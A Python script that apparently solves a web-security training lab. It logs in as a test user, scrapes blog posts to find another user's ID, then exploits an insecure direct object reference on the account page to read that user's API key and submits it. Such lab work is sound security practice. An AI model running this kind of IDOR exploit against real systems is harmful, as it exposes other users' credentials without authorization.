import requests
from urllib.parse import urljoin, parse_qs, urlparse
from bs4 import BeautifulSoup

session = requests.Session()

# base_url = input("Enter lab URL: ")
base_url = "https://0ac10035036a843a807e493d0043007e.web-security-academy.net/"

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

data = {
    "username": "wiener",
    "password": "peter",
    "csrf": csrf
}
print("=" * 60)
print("Logging in as wiener")
response = session.post(login_url, data=data)
print(f"Status Code: {response.status_code}")

print("=" * 60)

print("Finding User ID of user carlos")
# Get all postIds
response = session.get(base_url)
soup = BeautifulSoup(response.text, "html.parser")
post_link_div = soup.find_all("a", href=lambda href: href and "/post?postId=" in href)
unique_post_Ids = set()
for post_link in post_link_div:
    unique_post_Ids.add(post_link["href"])

# Find userId of user carlos from postIds
carlos_user_id = None
for postId_link in unique_post_Ids:
    response = session.get(urljoin(base_url, postId_link))
    soup = BeautifulSoup(response.text, "html.parser")
    author = soup.find("a", href=lambda href: href and "/blogs?userId" in href, string="carlos")

#   Storing userId of carlos
    if author:
        carlos_user_id = parse_qs(urlparse(author["href"]).query)["userId"][0]
        print(carlos_user_id)
        break
print("=" * 60)

# Changing id parameter to user carlos's user ID
print("Changing id parameter to carlos user's User ID")
my_account_url = f'my-account?id={carlos_user_id}'
response = session.get(urljoin(base_url, my_account_url))
soup = BeautifulSoup(response.text, "html.parser")
api_div = soup.find("div", string=lambda text: text and "Your API Key is: " in text)
api_key_string = api_div.get_text(strip=True)
print(api_key_string)
api_key = api_key_string.replace("Your API Key is:", "").strip()
# print(api_key)
print("=" * 60)

print("Submitting the API Key of Carlos as Solution")
data = {
    "answer": api_key
}
submit_endpoint = "/submitSolution"
response = session.post(urljoin(base_url, submit_endpoint), data=data)
if "true" in response.text:
    print("[+] API Key submitted successfully!")
else:
    print("[-] API Key submision failed!")
print("=" * 60)

response = session.get(base_url)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)

